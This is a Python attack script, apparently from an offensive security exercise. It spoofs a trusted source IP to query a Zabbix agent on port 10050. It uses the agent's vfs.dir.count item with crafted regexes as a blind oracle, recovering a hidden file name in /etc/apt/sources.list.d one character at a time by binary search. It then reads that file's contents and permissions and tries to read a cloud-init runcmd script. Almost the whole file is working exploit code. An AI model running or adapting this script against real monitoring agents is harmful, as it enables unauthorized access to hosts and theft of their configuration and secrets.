#!/usr/bin/env python3
import json
import os
import re
import string
import time

from zabbix_spoof import RawTCPClient, get_iface_ipv4, zabbix_query

IFACE = os.environ.get("IFACE", "eth0")
SRC_IP = os.environ.get("ZBX_SRC_IP", "92.53.116.111")
PORT = int(os.environ.get("ZBX_TARGET_PORT", "10050"))
APT = "/etc/apt/sources.list.d"
CHARS = list(string.ascii_lowercase + string.digits + "._-+")


def qb(client, target_ip, key, timeout=3.0):
    r = zabbix_query(client, SRC_IP, target_ip, PORT, key, retries=1, response_timeout=timeout)
    return (r.get("response") or {}).get("body"), r


def emit(tag, **kw):
    print(tag, json.dumps(kw, ensure_ascii=False))


def count(client, target_ip, d, rx, timeout=3.0):
    b, r = qb(client, target_ip, f"vfs.dir.count[{d},{rx}]", timeout=timeout)
    if isinstance(b, str) and b.strip().isdigit():
        return int(b.strip()), b
    return None, b


def esc(s):
    return re.escape(s)


def main():
    print("=== ZBX_EXTRACT2_BEGIN ===")
    print("UTC", time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()))
    own_ip = os.environ.get("OWN_IP") or get_iface_ipv4(IFACE)
    target_ip = os.environ.get("ZBX_TARGET_IP", own_ip)
    print("OWN_IP", own_ip, "TARGET", target_ip, "SRC", SRC_IP)
    client = RawTCPClient(IFACE, own_ip)
    try:
        # Sanity calibration with proper regex construction.
        for rx in (r"^.{10}$", r"^.{6}$"):
            c_path = "/opt" if rx.endswith("10}$") else "/var/lib/cloud/instances/408ae64c-97fe-4246-b538-e499f4f697c9/scripts"
            c, raw = count(client, target_ip, c_path, rx)
            emit("CALIB", path=c_path, regex=rx, count=c, raw=raw)

        # Find exact apt filename length.
        found_len = None
        for L in range(1, 121):
            c, raw = count(client, target_ip, APT, "^" + ".{" + str(L) + "}" + "$")
            if c == 1:
                found_len = L
                # emit("APT_LEN_HIT", length=L)
                break
        emit("APT_LEN", length=found_len)
        if found_len:
            name = ""
            ok = True
            for pos in range(found_len):
                lo, hi = 0, len(CHARS) - 1
                while lo < hi:
                    mid = (lo + hi) // 2
                    subset = CHARS[lo:mid + 1]
                    alt = "|".join(esc(c) for c in subset)
                    rx = "^" + esc(name) + "(" + alt + ").*$"
                    c, raw = count(client, target_ip, APT, rx)
                    if c is None:
                        emit("APT_ORACLE_ERR", pos=pos, rx=rx, raw=raw)
                        ok = False
                        break
                    if c > 0:
                        hi = mid
                    else:
                        lo = mid + 1
                if not ok:
                    break
                name += CHARS[lo]
            emit("APT_CANDIDATE", name=name, length=found_len)
            if ok:
                c, raw = count(client, target_ip, APT, "^" + esc(name) + "$")
                emit("APT_VERIFY", name=name, count=c, raw=raw)
                if c == 1:
                    perms, _ = qb(client, target_ip, f"vfs.file.permissions[{APT}/{name}]")
                    body, _ = qb(client, target_ip, f"vfs.file.contents[{APT}/{name}]")
                    emit("APT_FILE", name=name, perms=perms, body=body)

        # Also fetch smoke result for runcmd permission (denied) with mode/owner.
        run = "/var/lib/cloud/instances/408ae64c-97fe-4246-b538-e499f4f697c9/scripts/runcmd"
        for key in (f"vfs.file.permissions[{run}]", f"vfs.file.owner[{run},user,id]", f"vfs.file.owner[{run},group,id]", f"vfs.file.contents[{run}]"):
            b, _ = qb(client, target_ip, key)
            emit("RUNCMD", key=key, body=b)
    finally:
        client.close()
    print("=== ZBX_EXTRACT2_DONE ===")


if __name__ == "__main__":
    main()
